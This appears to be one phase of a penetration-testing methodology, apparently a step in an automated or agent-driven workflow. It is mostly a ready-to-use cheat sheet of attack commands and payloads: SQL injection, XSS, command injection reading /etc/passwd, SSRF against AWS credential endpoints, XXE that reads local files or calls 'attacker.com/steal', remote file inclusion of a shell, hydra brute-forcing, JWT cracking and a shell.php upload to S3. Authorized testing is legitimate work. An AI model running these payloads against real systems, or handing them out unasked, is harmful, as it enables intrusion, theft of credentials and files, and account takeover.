# Phase 3: Attack & Exploitation

## Objectives
- Confirm vulnerabilities
- Exploit findings
- Document evidence
- Generate POCs

## Web Vulnerabilities

### SQL Injection
```bash
# Automatic
sqlmap -u "https://target.com/page?id=1" --batch
sqlmap -r request.txt --batch

# Manual testing
# Boolean-based
' AND 1=1 --
' AND 1=2 --

# Time-based
' AND SLEEP(5) --
' AND (SELECT * FROM users)=BENCHMARK(5000000,MD5('A'))--

# UNION-based
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
```

### XSS
```bash
# Automated
xsstrike -u "https://target.com/search?q=test"

# Manual Payloads
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert('XSS')>
"><script>alert(String.fromCharCode(88,83,83))</script>
javascript:alert(document.domain)

# Stored XSS
# Test in comments, profiles, posts
```

### Command Injection
```bash
# Linux
; ls -la
`whoami`
$(whoami)
| cat /etc/passwd
&& whoami

# Windows
type C:\windows\win.ini
& dir
| dir

# Blind testing
; sleep 5
; ping -c 5 127.0.0.1
```

### SSRF
```bash
# AWS Metadata
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Filter Bypass
http://127.0.0.1
http://localhost
http://127.1/
http://2130706433/
http://[::1]/
http://127。0。0。1/ (fullwidth)
```

### XXE
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>

<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/steal">]>
<foo>&xxe;</foo>
```

### IDOR
```bash
# Parameter tampering
# Change IDs in URLs
https://target.com/user/profile?id=123
https://target.com/user/profile?id=124

# JSON body tampering
{"user_id": 123} -> {"user_id": 124}

# HTTP verb tampering
GET /admin/users -> POST /admin/users
```

### LFI/RFI
```bash
# Linux
/etc/passwd
/proc/self/environ
/proc/net/tcp
/var/log/apache2/access.log

# Wrapper
php://filter/convert.base64-encode/resource=index.php
data://text/plain;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+

# RFI
http://attacker.com/shell.txt
```

## Authentication Attacks

### Brute Force
```bash
# HTTP form
hydra -l admin -P passwords.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"

# HTTP basic
hydra -l admin -P passwords.txt target.com http-get /admin/

# SSH
hydra -l root -P passwords.txt ssh://target.com
```

### JWT Attacks
```bash
# Decode
cat jwt.txt | cut -d. -f1 | base64 -d

# Cracking
python3 jwt_tool.py <JWT> -C -d wordlist.txt

# Algorithm confusion
python3 jwt_tool.py <JWT> -A -HS256 -k public.pem
```

## API Attacks

### GraphQL
```graphql
# Introspection
{ __schema { types { name fields { name type { name } } } } }

# Injection
{ __typename }
' OR 1=1 --
" OR "1"="1

# Rate limiting bypass
# Add to headers:
X-Forwarded-For: 127.0.0.1
X-RateLimit-Limit: 1000
```

### Mass Assignment
```bash
# Add unexpected fields
{"role": "admin", "user_id": 123}
{"is_admin": true}
```

## Cloud Exploitation

### AWS
```bash
# Escalation paths
aws iam list-attached-user-policies --user-name username
aws sts get-caller-identity

# S3 takeover
aws s3 cp shell.php s3://bucket-name/ --acl public-read
```

## Exa Auto-Research for Exploits

When vulnerability is found:

| Vulnerability | Exa Search |
|--------------|------------|
| SQL Injection | SQL injection bypass techniques 2026 |
| XSS | XSS filter bypass 2026 |
| RCE | remote code execution exploit POC |
| Auth bypass | authentication bypass techniques |
| XXE | XXE exploitation techniques |

## POC Generation

For each confirmed vulnerability:

1. Capture HTTP request
2. Capture HTTP response showing impact
3. Document steps to reproduce
4. Calculate CVSS score
5. Screenshot evidence

## Next Phase
Proceed to: `/doc` - Documentation
